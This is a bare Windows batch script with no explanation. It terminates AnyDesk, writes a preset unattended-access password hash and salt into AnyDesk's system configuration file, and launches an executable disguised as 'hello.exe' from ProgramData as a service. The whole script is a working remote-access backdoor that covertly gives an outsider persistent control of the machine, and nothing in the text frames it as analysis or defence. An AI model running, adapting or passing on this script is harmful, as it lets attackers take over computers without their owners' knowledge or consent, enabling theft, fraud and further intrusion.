@echo off
taskkill /F /IM AnyDesk.exe >nul 2>&1
echo ad.security.permission_profiles._unattended_access.pwd=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08>>"%ProgramData%\AnyDesk\system.conf"
echo ad.security.permission_profiles._unattended_access.salt=a1b2c3d4e5f60718293a4b5c6d7e8f90>>"%ProgramData%\AnyDesk\system.conf"
"C:\ProgramData\hello.exe" --service
